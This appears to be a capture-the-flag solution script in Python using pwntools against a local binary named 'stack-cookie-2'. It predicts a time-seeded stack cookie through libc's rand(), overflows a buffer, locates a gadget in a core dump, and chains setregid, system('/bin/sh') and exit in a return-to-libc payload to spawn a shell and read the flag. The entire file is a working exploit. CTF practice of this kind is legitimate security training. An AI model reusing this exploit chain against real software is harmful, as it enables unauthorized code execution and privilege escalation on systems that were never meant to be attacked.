from pwn import *
import ctypes
import time
import re

context.arch = "i386"
libc_path = "/lib/i386-linux-gnu/libc.so.6"
LIBC_BASE = 0xf7dd2000

# This loads the C library so Python can mimic C's rand() logic exactly
libc_c = ctypes.CDLL("libc.so.6")

io = process('./stack-cookie-2')

# Synchronizing with the target's clock
t1 = int(time.time())
libc_c.srand(t1)
cookie1 = libc_c.rand()

# Core dump and shellcode from previous level but modified
io.sendline(b"A" * 132 + p32(cookie1) + b"B" * 16)
io.wait()
core = io.corefile
shellcode = b"\x5b\x5e\xc3"
addr = next(core.search(shellcode))

libc = ELF(libc_path)
setregid_addr = LIBC_BASE + libc.symbols['setregid']
system_addr   = LIBC_BASE + libc.symbols['system']
bin_sh_addr   = LIBC_BASE + next(libc.search(b'/bin/sh'))
exit_addr     = LIBC_BASE + libc.symbols['exit']

io = process('./stack-cookie-2')

# Getting the time again after core dump
t2 = int(time.time())
libc_c.srand(t2)
cookie2 = libc_c.rand()

# Same payload as previous level but modified
payload = b"A" * 132
payload += p32(cookie2)
payload += b"B" * 4

payload += p32(setregid_addr)
payload += p32(addr)
payload += p32(40204)
payload += p32(40204)

payload += p32(system_addr)
payload += p32(exit_addr)
payload += p32(bin_sh_addr)

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
